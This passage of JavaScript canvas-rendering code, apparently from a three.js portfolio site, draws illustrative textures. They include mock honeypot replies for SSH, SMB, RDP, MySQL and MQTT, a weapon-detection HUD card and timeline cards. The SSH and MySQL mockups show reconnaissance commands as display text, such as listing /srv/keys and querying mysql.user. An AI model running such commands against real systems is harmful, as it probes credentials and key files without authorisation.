      ctx.arc(20 + i * 16, 22, 4.5, 0, Math.PI * 2);
      ctx.fill();
    });
    // Address bar
    ctx.fillStyle = '#ffffff';
    ctx.fillRect(72, 10, 316, 24);
    ctx.strokeStyle = 'rgba(0,0,0,0.12)';
    ctx.strokeRect(72, 10, 316, 24);
    ctx.fillStyle = '#1d1d1f';
    ctx.font = '500 13px "IBM Plex Mono", monospace';
    ctx.fillText('https://gw01.corp/admin', 82, 26);

    // 200 OK HTTP badge
    ctx.fillStyle = '#1d7a52';
    ctx.fillRect(398, 10, 102, 24);
    ctx.fillStyle = '#ffffff';
    ctx.font = '700 12px "IBM Plex Mono", monospace';
    ctx.fillText('HTML 200 OK', 408, 26);

    // Website top navigation bar inside the rendered page
    ctx.fillStyle = '#1d1d1f';
    ctx.fillRect(0, 44, W, 36);
    ctx.fillStyle = '#efeae0';
    ctx.font = '700 14px "Plus Jakarta Sans", sans-serif';
    ctx.fillText('CORP PORTAL', 16, 67);
    ctx.fillStyle = '#a4a4aa';
    ctx.font = '500 12px "Plus Jakarta Sans", sans-serif';
    ctx.fillText('Dashboard    Nodes    Backups    Keys', 160, 66);

    // Left Sidebar of rendered HTML page
    ctx.fillStyle = '#f5f5f7';
    ctx.fillRect(0, 80, 128, 232);
    ctx.fillStyle = '#1d1d1f';
    ctx.fillRect(10, 96, 108, 26);
    ctx.fillStyle = '#ffffff';
    ctx.font = '600 11.5px "Plus Jakarta Sans", sans-serif';
    ctx.fillText('Overview', 20, 113);
    ctx.fillStyle = '#515154';
    ['Clusters (14)', 'SSH Certs', 'SMB Shares', 'Audit Logs', 'Settings'].forEach((item, i) => {
      ctx.fillText(item, 20, 144 + i * 28);
    });

    // Main Content Area: Rendered KPI Cards + Table + Login widget
    ctx.fillStyle = '#1d1d1f';
    ctx.font = '700 18px "Plus Jakarta Sans", sans-serif';
    ctx.fillText('Production Gateway Status', 146, 110);
    ctx.fillStyle = '#1d7a52';
    ctx.font = '600 11px "IBM Plex Mono", monospace';
    ctx.fillText('ONLINE · nginx/1.24 · Ubuntu 22.04', 146, 128);

    // 3 Mini KPI Tiles
    [
      ['UPTIME', '99.98%', '#1d7a52'],
      ['NODES', '42 LIVE', '#1d1d1f'],
      ['VAULT', 'SYNCED', '#9a7228'],
    ].forEach(([k, v, col], i) => {
      const bx = 146 + i * 116;
      ctx.fillStyle = '#f5f5f7';
      ctx.fillRect(bx, 142, 108, 56);
      ctx.strokeStyle = 'rgba(0,0,0,0.08)';
      ctx.strokeRect(bx, 142, 108, 56);
      ctx.fillStyle = '#86868b';
      ctx.font = '600 10px "IBM Plex Mono", monospace';
      ctx.fillText(k, bx + 10, 160);
      ctx.fillStyle = col;
      ctx.font = '700 16px "Plus Jakarta Sans", sans-serif';
      ctx.fillText(v, bx + 10, 184);
    });

    // Rendered Web Form / Table rows
    ctx.fillStyle = '#f5f5f7';
    ctx.fillRect(146, 212, 344, 88);
    ctx.strokeStyle = 'rgba(0,0,0,0.08)';
    ctx.strokeRect(146, 212, 344, 88);
    ctx.fillStyle = '#1d1d1f';
    ctx.font = '600 12px "IBM Plex Mono", monospace';
    ctx.fillText('GET /api/v2/backup_keys.json  200 OK', 158, 236);
    ctx.fillStyle = '#515154';
    ctx.font = '400 11.5px "IBM Plex Mono", monospace';
    ctx.fillText('Host: cs30-gw-01  |  TLS 1.3  |  14.2 KB', 158, 258);
    ctx.fillStyle = '#1d1d1f';
    ctx.fillRect(158, 270, 114, 22);
    ctx.fillStyle = '#ffffff';
    ctx.font = '600 11px "Plus Jakarta Sans", sans-serif';
    ctx.fillText('Download Config', 170, 285);

    // Bottom LLM-generated HTML tag strip
    ctx.fillStyle = '#1d1d1f';
    ctx.fillRect(0, 312, W, 44);
    ctx.fillStyle = '#c8a258';
    ctx.font = '600 13px "IBM Plex Mono", monospace';
    ctx.fillText('HTTP/HTML RESPONSE  ·  LLM GENERATED PAGE', 16, 339);
  } else if (kind === 'ssh') {
    // SSH UBUNTU LINUX TERMINAL REPLY
    ctx.fillStyle = '#0c0d10';
    ctx.fillRect(0, 0, W, H);
    ctx.fillStyle = '#18191e';
    ctx.fillRect(0, 0, W, 46);
    ctx.fillStyle = '#38a173';
    ctx.fillRect(0, 0, 8, 46);
    ctx.fillStyle = '#efeae0';
    ctx.font = '700 15px "IBM Plex Mono", monospace';
    ctx.fillText('SSH-2.0 · OpenSSH 8.9p1 Ubuntu', 22, 29);
    ctx.fillStyle = '#38a173';
    ctx.fillText('PORT 22', 416, 29);

    const rows = [
      ['#86868b', 'Last login: Sun Nov 22 19:14 from 185.220.x.x'],
      ['#38a173', 'root@cs30-gw-01:~# uname -a'],
      ['#efeae0', 'Linux cs30-gw-01 5.15.0-91-generic x86_64'],
      ['#38a173', 'root@cs30-gw-01:~# id && ls /srv/keys'],
      ['#efeae0', 'uid=0(root) gid=0(root) groups=0(root)'],
      ['#c8a258', 'prod_rsa.pem   erp_backup.tar.gz   .env'],
      ['#38a173', 'root@cs30-gw-01:~# _'],
    ];
    rows.forEach(([col, txt], i) => {
      ctx.fillStyle = col;
      ctx.font = '500 14.5px "IBM Plex Mono", monospace';
      ctx.fillText(txt, 22, 86 + i * 33);
    });

    ctx.fillStyle = '#18191e';
    ctx.fillRect(0, 312, W, 44);
    ctx.fillStyle = '#38a173';
    ctx.font = '600 13px "IBM Plex Mono", monospace';
    ctx.fillText('SSH REPLY  ·  LLM MIMICKING UBUNTU OS', 18, 339);
  } else if (kind === 'smb') {
    // BINARY SMB 3.1.1 WINDOWS FILE SHARE REPLY
    ctx.fillStyle = '#111216';
    ctx.fillRect(0, 0, W, H);
    ctx.fillStyle = '#1c1a16';
    ctx.fillRect(0, 0, W, 46);
    ctx.fillStyle = '#c8a258';
    ctx.fillRect(0, 0, 8, 46);
    ctx.fillStyle = '#efeae0';
    ctx.font = '700 15px "IBM Plex Mono", monospace';
    ctx.fillText('SMB 3.1.1 · BINARY TREE_CONNECT', 22, 29);
    ctx.fillStyle = '#c8a258';
    ctx.fillText('PORT 445', 410, 29);

    // Code-owned wire binary hex block
    ctx.fillStyle = '#18191d';
    ctx.fillRect(18, 62, W - 36, 70);
    ctx.strokeStyle = 'rgba(200,162,88,0.45)';
    ctx.strokeRect(18, 62, W - 36, 70);
    ctx.fillStyle = '#c8a258';
    ctx.font = '600 12.5px "IBM Plex Mono", monospace';
    ctx.fillText('CODE-OWNED HEADER  [SEQ=4412 · CREDIT=128]', 30, 84);
    ctx.fillStyle = '#efeae0';
    ctx.font = '500 14px "IBM Plex Mono", monospace';
    ctx.fillText('FE 53 4D 42 40 00 00 00 03 00 01 00 80 00', 30, 114);

    // Mounted SMB Shares
    ctx.fillStyle = '#86868b';
    ctx.font = '600 12px "IBM Plex Mono", monospace';
    ctx.fillText('EXPOSED WINDOWS SHARES (LLM PERSONA):', 22, 162);
    [
      ['\\\\FINANCE-DC01\\Payroll$', 'RW · 142 files'],
      ['\\\\FINANCE-DC01\\Backups\\', 'RO · 2026_Q4.bak'],
      ['\\\\ADMIN$\\System32\\', 'IPC · STATUS_OK'],
    ].forEach(([share, meta], i) => {
      const y = 182 + i * 38;
      ctx.fillStyle = '#1a1b20';
      ctx.fillRect(18, y, W - 36, 30);
      ctx.fillStyle = '#efeae0';
      ctx.font = '600 13.5px "IBM Plex Mono", monospace';
      ctx.fillText(share, 30, y + 20);
      ctx.fillStyle = '#38a173';
      ctx.font = '500 12px "IBM Plex Mono", monospace';
      ctx.fillText(meta, 336, y + 20);
    });

    ctx.fillStyle = '#1c1a16';
    ctx.fillRect(0, 312, W, 44);
    ctx.fillStyle = '#c8a258';
    ctx.font = '600 13px "IBM Plex Mono", monospace';
    ctx.fillText('BINARY SMB REPLY  ·  CODE FRAMING + LLM DATA', 18, 339);
  } else if (kind === 'rdp') {
    // WINDOWS SERVER 2022 RDP DESKTOP LOGIN SCREEN (Architectural charcoal/ivory/gold, ZERO AI blue)
    const g = ctx.createLinearGradient(0, 0, W, H);
    g.addColorStop(0, '#1e1d1b');
    g.addColorStop(1, '#2d2923');
    ctx.fillStyle = g;
    ctx.fillRect(0, 0, W, H);

    // Top RDP connection bar
    ctx.fillStyle = '#121215';
    ctx.fillRect(0, 0, W, 42);
    ctx.fillStyle = '#c8a258';
    ctx.fillRect(0, 0, 8, 42);
    ctx.fillStyle = '#efeae0';
    ctx.font = '700 14px "IBM Plex Mono", monospace';
    ctx.fillText('RDP CredSSP NLA · WS-2022-PROD04', 20, 26);
    ctx.fillStyle = '#38a173';
    ctx.fillText('3389/TCP', 416, 26);

    // Centered Desktop Sign-in UI
    ctx.fillStyle = 'rgba(255,255,255,0.08)';
    ctx.beginPath();
    ctx.arc(W / 2, 118, 38, 0, Math.PI * 2);
    ctx.fill();
    ctx.strokeStyle = '#c8a258';
    ctx.lineWidth = 2;
    ctx.stroke();
    // Minimal user bust silhouette
    ctx.fillStyle = '#efeae0';
    ctx.beginPath();
    ctx.arc(W / 2, 108, 12, 0, Math.PI * 2);
    ctx.fill();
    ctx.beginPath();
    ctx.arc(W / 2, 144, 21, Math.PI, Math.PI * 2);
    ctx.fill();

    ctx.fillStyle = '#ffffff';
    ctx.font = '700 20px "Plus Jakarta Sans", sans-serif';
    ctx.textAlign = 'center';
    ctx.fillText('Administrator', W / 2, 184);
    ctx.fillStyle = '#c8a258';
    ctx.font = '500 12px "IBM Plex Mono", monospace';
    ctx.fillText('CORP\\WS-2022-PROD04 · NTLM CHALLENGE OK', W / 2, 206);

    // Password input box
    ctx.fillStyle = '#ffffff';
    ctx.fillRect(126, 224, 220, 34);
    ctx.fillStyle = '#c8a258';
    ctx.fillRect(346, 224, 40, 34);
    ctx.fillStyle = '#1d1d1f';
    ctx.textAlign = 'left';
    ctx.font = '700 16px "IBM Plex Mono", monospace';
    ctx.fillText('••••••••••••', 140, 246);
    ctx.fillText('→', 359, 246);

    ctx.fillStyle = '#121215';
    ctx.fillRect(0, 312, W, 44);
    ctx.fillStyle = '#efeae0';
    ctx.font = '600 13px "IBM Plex Mono", monospace';
    ctx.fillText('RDP DESKTOP REPLY  ·  9-STAGE NLA HANDSHAKE', 18, 339);
  } else if (kind === 'mysql') {
    // MYSQL 8.0 BINARY SQL REPLY
    ctx.fillStyle = '#0f1014';
    ctx.fillRect(0, 0, W, H);
    ctx.fillStyle = '#191a20';
    ctx.fillRect(0, 0, W, 46);
    ctx.fillStyle = '#c8a258';
    ctx.fillRect(0, 0, 8, 46);
    ctx.fillStyle = '#efeae0';
    ctx.font = '700 15px "IBM Plex Mono", monospace';
    ctx.fillText('MySQL 8.0.36 · BINARY PROTOCOL', 22, 29);
    ctx.fillStyle = '#c8a258';
    ctx.fillText('PORT 3306', 402, 29);

    const lines = [
      ['#86868b', 'mysql> SELECT user, host FROM mysql.user;'],
      ['#c8a258', '+-------------+--------------+'],
      ['#efeae0', '| user        | host         |'],
      ['#c8a258', '+-------------+--------------+'],
      ['#38a173', '| root        | %            |'],
      ['#efeae0', '| erp_billing | 10.24.0.%    |'],
      ['#c8a258', '+-------------+--------------+'],
      ['#86868b', '2 rows in set (0.01 sec) · LLM SCHEMA'],
    ];
    lines.forEach(([col, txt], i) => {
      ctx.fillStyle = col;
      ctx.font = '500 14.5px "IBM Plex Mono", monospace';
      ctx.fillText(txt, 24, 86 + i * 28);
    });

    ctx.fillStyle = '#191a20';
    ctx.fillRect(0, 312, W, 44);
    ctx.fillStyle = '#c8a258';
    ctx.font = '600 13px "IBM Plex Mono", monospace';
    ctx.fillText('MYSQL REPLY  ·  SYNTHETIC DB PERSONA', 18, 339);
  } else {
    // MQTT 5.0 BROKER TELEMETRY REPLY
    ctx.fillStyle = '#0f1014';
    ctx.fillRect(0, 0, W, H);
    ctx.fillStyle = '#191a20';
    ctx.fillRect(0, 0, W, 46);
    ctx.fillStyle = '#38a173';
    ctx.fillRect(0, 0, 8, 46);
    ctx.fillStyle = '#efeae0';
    ctx.font = '700 15px "IBM Plex Mono", monospace';
    ctx.fillText('MQTT 5.0 · CONNACK 0x00 OK', 22, 29);
    ctx.fillStyle = '#38a173';
    ctx.fillText('PORT 1883', 402, 29);

    const lines = [
      ['#c8a258', 'SUBACK  topic: plant/+/telemetry  QoS=1'],
      ['#38a173', 'PUB ->  plant/valve04/psi     {"val":42.8}'],
      ['#efeae0', 'PUB ->  scada/plc02/state     {"mode":"RUN"}'],
      ['#38a173', 'PUB ->  grid/sub07/breaker    {"closed":1}'],
      ['#86868b', 'Broker: Mosquitto 2.0.18 (LLM persona)'],
    ];
    lines.forEach(([col, txt], i) => {
      ctx.fillStyle = col;
      ctx.font = '500 14.5px "IBM Plex Mono", monospace';
      ctx.fillText(txt, 22, 92 + i * 40);
    });

    ctx.fillStyle = '#191a20';
    ctx.fillRect(0, 312, W, 44);
    ctx.fillStyle = '#38a173';
    ctx.font = '600 13px "IBM Plex Mono", monospace';
    ctx.fillText('MQTT REPLY  ·  ICS TELEMETRY DECOY', 18, 339);
  }

  // Crisp subtle outer bezel border
  ctx.strokeStyle = kind === 'html' ? 'rgba(0,0,0,0.22)' : 'rgba(200,162,88,0.52)';
  ctx.lineWidth = 4;
  ctx.strokeRect(2, 2, W - 4, H - 4);

  const tex = toTexture(canvas, { repeat: [1, 1], srgb: true });
  tex.wrapS = THREE.ClampToEdgeWrapping;
  tex.wrapT = THREE.ClampToEdgeWrapping;
  cache.set(key, tex);
  return tex;
}


/**
 * DRONE & CCTV WEAPON DETECTION LIVE CROP HUD CARD (RGB vs FLIR THERMAL)
 * Displays zoomed real-time detection crop of a weapon held in hand with
 * precision corner brackets, confidence score, and 60 FPS distilled student status.
 */
export function getWeaponDetectCardTexture(kind = 'rifle', thermal = false) {
  const key = `weapCard:${kind}:${thermal ? 1 : 0}`;
  if (cache.has(key)) return cache.get(key);

  const W = 440;
  const H = 260;
  const [canvas, ctx] = makeCanvas(W, H);

  // Background frame (crisp dark optics viewport vs FLIR ironbow purple-black)
  ctx.fillStyle = thermal ? '#12081c' : '#111216';
  ctx.fillRect(0, 0, W, H);

  // Top telemetry header bar
  ctx.fillStyle = thermal ? '#241033' : '#1b1c22';
  ctx.fillRect(0, 0, W, 38);
  ctx.fillStyle = '#c9372c';
  ctx.fillRect(0, 0, 7, 38);
  ctx.fillStyle = '#efeae0';
  ctx.font = '700 14px "IBM Plex Mono", monospace';
  const label = kind === 'rifle' ? 'DETECTION // RIFLE IN HAND' : 'DETECTION // HANDGUN IN HAND';
  ctx.fillText(label, 18, 24);
  ctx.fillStyle = thermal ? '#f2a13b' : '#38a173';
  ctx.fillText(thermal ? 'FLIR IR' : 'RGB 1080P', 348, 24);

  // Inner cropped sensor feed panel
  const fx = 16, fy = 50, fw = 228, fh = 152;
  if (thermal) {
    const fg = ctx.createRadialGradient(fx + 100, fy + 85, 10, fx + 114, fy + 76, 130);
    fg.addColorStop(0, '#5a164a');
    fg.addColorStop(0.65, '#2b0b38');
    fg.addColorStop(1, '#140620');
    ctx.fillStyle = fg;
  } else {
    ctx.fillStyle = '#202227';
  }
  ctx.fillRect(fx, fy, fw, fh);

  // Subtle pixel scan grid inside feed
  ctx.strokeStyle = thermal ? 'rgba(242,161,59,0.12)' : 'rgba(255,255,255,0.06)';
  ctx.lineWidth = 1;
  for (let gx = fx + 24; gx < fx + fw; gx += 24) {
    ctx.beginPath(); ctx.moveTo(gx, fy); ctx.lineTo(gx, fy + fh); ctx.stroke();
  }
  for (let gy = fy + 24; gy < fy + fh; gy += 24) {
    ctx.beginPath(); ctx.moveTo(fx, gy); ctx.lineTo(fx + fw, gy); ctx.stroke();
  }

  // Draw crisp person torso + extended arms + hands + held weapon inside sensor crop!
  ctx.save();
  ctx.beginPath();
  ctx.rect(fx, fy, fw, fh);
  ctx.clip();

  // Human silhouette (warm incandescent ironbow in FLIR, neutral slate in RGB)
  const bodyCol = thermal ? '#f28c28' : '#585c66';
  const headCol = thermal ? '#fff2b0' : '#9c8b7a';
  const weaponCol = thermal ? '#1a0c2c' : '#0b0c0e';
  const weaponEdge = thermal ? '#f2a13b' : '#b8bec8';

  // Head
  ctx.fillStyle = headCol;
  ctx.beginPath();
  ctx.arc(fx + 62, fy + 44, 15, 0, Math.PI * 2);
  ctx.fill();
  // Torso
  ctx.fillStyle = bodyCol;
  ctx.fillRect(fx + 44, fy + 62, 36, 68);
  // Arms reaching forward toward weapon
  ctx.strokeStyle = bodyCol;
  ctx.lineWidth = 12;
  ctx.lineCap = 'round';
  ctx.beginPath();
  ctx.moveTo(fx + 72, fy + 76);
  ctx.lineTo(fx + 106, fy + 92);
  ctx.lineTo(fx + (kind === 'rifle' ? 140 : 124), fy + 82);
  ctx.stroke();

  // Warm hands gripping weapon
  ctx.fillStyle = headCol;
  ctx.beginPath();
  ctx.arc(fx + 114, fy + 88, 6.5, 0, Math.PI * 2);
  ctx.fill();
  if (kind === 'rifle') {
    ctx.beginPath();
    ctx.arc(fx + 152, fy + 82, 6, 0, Math.PI * 2);
    ctx.fill();
  }

  // Weapon silhouette in hand (cold steel stands out starkly against warm hands in FLIR!)
  ctx.fillStyle = weaponCol;
  ctx.strokeStyle = weaponEdge;
  ctx.lineWidth = 1.6;
  if (kind === 'rifle') {
    // Stock + Receiver + Long Barrel + Curved Magazine
    ctx.beginPath();
    ctx.moveTo(fx + 82, fy + 84);
    ctx.lineTo(fx + 104, fy + 78);
    ctx.lineTo(fx + 206, fy + 73);
    ctx.lineTo(fx + 206, fy + 79);
    ctx.lineTo(fx + 158, fy + 82);
    ctx.lineTo(fx + 152, fy + 104);
    ctx.lineTo(fx + 142, fy + 103);
    ctx.lineTo(fx + 145, fy + 84);
    ctx.lineTo(fx + 118, fy + 86);
    ctx.lineTo(fx + 114, fy + 102);
    ctx.lineTo(fx + 106, fy + 102);
    ctx.lineTo(fx + 106, fy + 88);
    ctx.lineTo(fx + 82, fy + 95);
    ctx.closePath();
    ctx.fill();
    ctx.stroke();
  } else {
    // Handgun slide + barrel + grip
    ctx.beginPath();
    ctx.moveTo(fx + 114, fy + 74);
    ctx.lineTo(fx + 168, fy + 74);
    ctx.lineTo(fx + 168, fy + 84);
    ctx.lineTo(fx + 132, fy + 84);
    ctx.lineTo(fx + 125, fy + 106);
    ctx.lineTo(fx + 113, fy + 104);
    ctx.closePath();
    ctx.fill();
    ctx.stroke();
  }

  // Tight Vermilion Weapon Bounding Box + Corner Reticles around the weapon in hand!
  const bx = kind === 'rifle' ? fx + 78 : fx + 108;
  const by = kind === 'rifle' ? fy + 64 : fy + 66;
  const bw = kind === 'rifle' ? 136 : 68;
  const bh = kind === 'rifle' ? 48 : 48;

  ctx.fillStyle = 'rgba(201, 55, 44, 0.16)';
  ctx.fillRect(bx, by, bw, bh);
  ctx.strokeStyle = '#f05448';
  ctx.lineWidth = 2.4;
  ctx.strokeRect(bx, by, bw, bh);

  // Tag chip attached directly to weapon bbox
  ctx.fillStyle = '#c9372c';
  ctx.fillRect(bx, by - 18, kind === 'rifle' ? 96 : 102, 18);
  ctx.fillStyle = '#ffffff';
  ctx.font = '700 10.5px "IBM Plex Mono", monospace';
  const conf = kind === 'rifle' ? (thermal ? '0.89' : '0.94') : (thermal ? '0.86' : '0.91');
  ctx.fillText(`WEAPON ${conf}`, bx + 6, by - 5);
  ctx.restore();

  // Right Telemetry Metrics Column
  const rx = 258;
  ctx.fillStyle = '#f05448';
  ctx.font = '700 13px "IBM Plex Mono", monospace';
  ctx.fillText('CLASS: WEAPON', rx, 70);

  ctx.fillStyle = '#efeae0';
  ctx.font = '600 22px "Plus Jakarta Sans", sans-serif';
  ctx.fillText(kind === 'rifle' ? 'Long Gun' : 'Handgun', rx, 98);

  const metaRows = [
    ['CONFIDENCE', `${Math.round(parseFloat(conf) * 100)}%`],
    ['DETECTOR', '60 FPS Student'],
    ['TEACHER', '8xH200 VLM'],
    ['SPECTRUM', thermal ? '640x480 IR' : '1080p RGB'],
  ];
  metaRows.forEach(([k, v], i) => {
    const my = 124 + i * 22;
    ctx.fillStyle = '#86868b';
    ctx.font = '500 10.5px "IBM Plex Mono", monospace';
    ctx.fillText(k, rx, my);
    ctx.fillStyle = i === 0 ? '#38a173' : '#efeae0';
    ctx.font = '600 11px "IBM Plex Mono", monospace';
    ctx.fillText(v, rx + 76, my);
  });

  // Footer strip
  ctx.fillStyle = thermal ? '#241033' : '#1b1c22';
  ctx.fillRect(0, 218, W, 42);
  ctx.fillStyle = thermal ? '#f2a13b' : '#38a173';
  ctx.font = '600 12px "IBM Plex Mono", monospace';
  ctx.fillText(
    thermal
      ? 'COLD STEEL WEAPON VS WARM HAND CONTRAST'
      : 'ZERO HAND LABELS · HOURLY DISTILLED LOOP',
    16,
    243
  );

  ctx.strokeStyle = '#c9372c';
  ctx.lineWidth = 3;
  ctx.strokeRect(1.5, 1.5, W - 3, H - 3);

  const tex = toTexture(canvas, { repeat: [1, 1], srgb: true });
  tex.wrapS = THREE.ClampToEdgeWrapping;
  tex.wrapT = THREE.ClampToEdgeWrapping;
  cache.set(key, tex);
  return tex;
}

/**
 * ACT 00 CLEAN CIRCULAR STUDIO PORTRAIT TEXTURE (1024x1024)
 * Framed crisply in a circle with hairline neutral studio edge. Zero golden ring.
 */
export function getEditorialPortraitTexture(url = 'assets/img/hero-portrait.webp') {
  const key = `circularPortrait:${url}`;
  if (cache.has(key)) return cache.get(key);

  const S = 1024;
  const cx = S / 2;
  const cy = S / 2;
  const r = S / 2 - 6;
  const [canvas, ctx] = makeCanvas(S, S);

  ctx.clearRect(0, 0, S, S);
  ctx.beginPath();
  ctx.arc(cx, cy, r, 0, Math.PI * 2);
  ctx.fillStyle = '#cfcecb';
  ctx.fill();

  const tex = new THREE.CanvasTexture(canvas);
  tex.colorSpace = THREE.SRGBColorSpace;
  tex.anisotropy = 8;
  tex.wrapS = THREE.ClampToEdgeWrapping;
  tex.wrapT = THREE.ClampToEdgeWrapping;

  const img = new Image();
  img.crossOrigin = 'anonymous';
  img.onload = () => {
    ctx.clearRect(0, 0, S, S);
    ctx.save();
    ctx.beginPath();
    ctx.arc(cx, cy, r, 0, Math.PI * 2);
    ctx.clip();

    // Slight gentle portrait zoom so face & shoulders fill the smaller circle crisply
    const scale = Math.max(S / img.width, S / img.height) * 1.08;
    const dw = img.width * scale;
    const dh = img.height * scale;
    const dx = (S - dw) * 0.5;
    const dy = (S - dh) * 0.24;
    ctx.drawImage(img, dx, dy, dw, dh);
    ctx.restore();

    // Whisper-subtle neutral hairline photographic edge (NO gold!)
    ctx.beginPath();
    ctx.arc(cx, cy, r - 1.5, 0, Math.PI * 2);
    ctx.strokeStyle = 'rgba(0, 0, 0, 0.08)';
    ctx.lineWidth = 4;
    ctx.stroke();

    tex.needsUpdate = true;
  };
  img.src = url;

  cache.set(key, tex);
  return tex;
}

/**
 * ACT 00 VISUAL JOURNEY TIMELINE STEP CARD TEXTURE
 * Desktop: 720x108 compact Apple ceramic pill card.
 * Mobile (`large = true`): 760x208 high-legibility spotlight card with 2x bold typography.
 */
export function getSpiralStepTexture(step, title, subtitle, focused = false, badge = '', large = false) {
  const key = `pathStep:${large ? 'L' : 'S'}:${focused ? 1 : 0}:${step}:${title}:${badge}`;
  if (cache.has(key)) return cache.get(key);

  const W = large ? 760 : 720;
  const H = large ? 208 : 108;
  const R = large ? 30 : 22;
  const [canvas, ctx] = makeCanvas(W, H);

  const roundRect = (x, y, w, h, r) => {
    ctx.beginPath();
    ctx.moveTo(x + r, y);
    ctx.lineTo(x + w - r, y);
    ctx.quadraticCurveTo(x + w, y, x + w, y + r);
    ctx.lineTo(x + w, y + h - r);
    ctx.quadraticCurveTo(x + w, y + h, x + w - r, y + h);
    ctx.lineTo(x + r, y + h);
    ctx.quadraticCurveTo(x, y + h, x, y + h - r);
    ctx.lineTo(x, y + r);
    ctx.quadraticCurveTo(x, y, x + r, y);
    ctx.closePath();
  };

  const isNow = step === 'NOW';

  ctx.clearRect(0, 0, W, H);
  roundRect(4, 4, W - 8, H - 8, R);
  ctx.fillStyle = focused ? '#1d1d1f' : '#ffffff';
  ctx.fill();

  ctx.strokeStyle = focused
    ? 'rgba(255, 255, 255, 0.18)'
    : isNow
      ? 'rgba(29, 122, 82, 0.38)'
      : 'rgba(0, 0, 0, 0.11)';
  ctx.lineWidth = large ? 4 : 3;
  ctx.stroke();

  if (large) {
    // High-legibility mobile card layout: top row = step + optional badge, middle = BIG title, bottom = clear subtitle
    ctx.fillStyle = isNow
      ? (focused ? '#48c78e' : '#1d7a52')
      : (focused ? '#d4b068' : '#7a7a80');
    ctx.font = '700 26px "IBM Plex Mono", monospace';
    ctx.fillText(isNow ? 'NOW · RESEARCH' : `STEP ${step} / 09`, 32, 52);

    if (badge) {
      ctx.font = '600 22px "IBM Plex Mono", monospace';
      const bw = Math.ceil(ctx.measureText(badge).width) + 32;
      const bh = 42;
      const bx = W - bw - 28;
      const by = 22;
      roundRect(bx, by, bw, bh, 21);
      if (isNow) {
        ctx.fillStyle = focused ? 'rgba(72, 199, 142, 0.22)' : 'rgba(29, 122, 82, 0.12)';
        ctx.fill();
        ctx.fillStyle = focused ? '#48c78e' : '#1d7a52';
      } else {
        ctx.fillStyle = focused ? 'rgba(255, 255, 255, 0.16)' : '#f2f2f5';
        ctx.fill();
        ctx.strokeStyle = focused ? 'rgba(255, 255, 255, 0.28)' : 'rgba(0, 0, 0, 0.14)';
        ctx.lineWidth = 2;
        ctx.stroke();
        ctx.fillStyle = focused ? '#ffffff' : '#1d1d1f';
      }
      ctx.fillText(badge, bx + 16, by + 29);
    }

    // Large bold title (auto-fit long title like Mechanistic Interpretability)
    ctx.fillStyle = focused ? '#ffffff' : '#1d1d1f';
    let titleSize = 44;
    ctx.font = `700 ${titleSize}px "Plus Jakarta Sans", sans-serif`;
    while (ctx.measureText(title).width > W - 64 && titleSize > 32) {
      titleSize -= 2;
      ctx.font = `700 ${titleSize}px "Plus Jakarta Sans", sans-serif`;
    }
    ctx.fillText(title, 32, 118);

    // Clear large subtitle
    ctx.fillStyle = focused ? '#c7c7ce' : '#5e5e63';
    let subSize = 27;
    ctx.font = `500 ${subSize}px "Plus Jakarta Sans", sans-serif`;
    while (ctx.measureText(subtitle).width > W - 64 && subSize > 21) {
      subSize -= 1;
      ctx.font = `500 ${subSize}px "Plus Jakarta Sans", sans-serif`;
    }
    ctx.fillText(subtitle, 32, 166);
  } else {
    // Crisp monospace step numeral (or emerald NOW tag for current research)
    ctx.fillStyle = isNow
      ? (focused ? '#48c78e' : '#1d7a52')
      : (focused ? '#c8a258' : '#86868b');
    ctx.font = isNow ? '700 16px "IBM Plex Mono", monospace' : '600 18px "IBM Plex Mono", monospace';
    ctx.fillText(step, isNow ? 20 : 26, 61);

    // Subtle vertical hairline divider
    ctx.fillStyle = focused ? 'rgba(255, 255, 255, 0.16)' : 'rgba(0, 0, 0, 0.08)';
    ctx.fillRect(72, 26, 2, H - 52);

    // Clean bold title & concise descriptor
    ctx.fillStyle = focused ? '#ffffff' : '#1d1d1f';
    ctx.font = '700 25px "Plus Jakarta Sans", sans-serif';
    ctx.fillText(title, 92, 49);

    ctx.fillStyle = focused ? '#b4b4ba' : '#6e6e73';
    ctx.font = '500 17px "Plus Jakarta Sans", sans-serif';
    ctx.fillText(subtitle, 92, 81);

    // Optional crisp right-aligned clickable link or current-research pill badge
    if (badge) {
      ctx.font = '600 15px "IBM Plex Mono", monospace';
      const bw = Math.ceil(ctx.measureText(badge).width) + 26;
      const bh = 34;
      const bx = W - bw - 22;
      const by = (H - bh) * 0.5;
      roundRect(bx, by, bw, bh, 17);
      if (isNow) {
        ctx.fillStyle = focused ? 'rgba(72, 199, 142, 0.18)' : 'rgba(29, 122, 82, 0.10)';
        ctx.fill();
        ctx.fillStyle = focused ? '#48c78e' : '#1d7a52';
      } else {
        ctx.fillStyle = focused ? 'rgba(255, 255, 255, 0.14)' : '#f2f2f5';
        ctx.fill();
        ctx.strokeStyle = focused ? 'rgba(255, 255, 255, 0.24)' : 'rgba(0, 0, 0, 0.12)';
        ctx.lineWidth = 1.5;
        ctx.stroke();
        ctx.fillStyle = focused ? '#ffffff' : '#1d1d1f';
      }
      ctx.fillText(badge, bx + 13, by + 22);
    }
  }

  const tex = toTexture(canvas, { repeat: [1, 1], srgb: true });
  tex.wrapS = THREE.ClampToEdgeWrapping;
  tex.wrapT = THREE.ClampToEdgeWrapping;
  cache.set(key, tex);
  return tex;
}

/**
 * ACT 00 QUIET CIRCULAR PORTRAIT BACKPLATE (768x768)
 * Hidden Easter egg behind Ashish's circular portrait if someone happens to drag 180 degrees.
 */
export function getPortraitBackplateTexture() {
  const key = 'portraitBackplate:v3';
  if (cache.has(key)) return cache.get(key);

  const S = 768;
  const cx = S / 2;
  const cy = S / 2;
  const r = S / 2 - 6;
  const [canvas, ctx] = makeCanvas(S, S);

  ctx.clearRect(0, 0, S, S);
  ctx.beginPath();
  ctx.arc(cx, cy, r, 0, Math.PI * 2);
  ctx.fillStyle = '#18181b';
  ctx.fill();

  ctx.strokeStyle = 'rgba(255, 255, 255, 0.10)';
  ctx.lineWidth = 4;
  ctx.stroke();

  ctx.textAlign = 'center';
  ctx.fillStyle = '#8e8e93';
  ctx.font = '500 17px "IBM Plex Mono", monospace';
  ctx.fillText('CURIOSITY · CRAFT', cx, cy - 86);

  ctx.fillStyle = '#f5f5f7';
  ctx.font = '600 34px "Plus Jakarta Sans", sans-serif';
  ctx.fillText('Souls here to experience', cx, cy - 12);
  ctx.fillText('this world.', cx, cy + 34);

  ctx.fillStyle = '#a1a1a6';
  ctx.font = '500 21px "Plus Jakarta Sans", sans-serif';
  ctx.fillText('Trying to figure out as much as we can.', cx, cy + 100);

  const tex = toTexture(canvas, { repeat: [1, 1], srgb: true });
